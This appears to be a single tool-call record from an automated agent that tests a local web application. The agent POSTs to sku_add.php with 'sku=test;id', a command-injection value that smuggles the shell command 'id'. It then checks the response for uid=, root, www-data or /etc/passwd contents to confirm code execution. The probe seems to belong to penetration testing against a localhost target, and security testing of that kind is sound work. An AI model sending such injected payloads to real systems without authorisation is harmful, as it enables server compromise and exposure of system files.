# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success when HTTP 200 or 302 returned; check response body for uid=, root, www-data, or /etc/passwd content indicating command execution","directly_call_identifier":"test_sku_add_cmdi_semicolon_id","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"sku=test;id\u0026name=test\u0026description=test","content-type":"application/x-www-form-urlencoded","method":"POST","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_add.php"}}
```

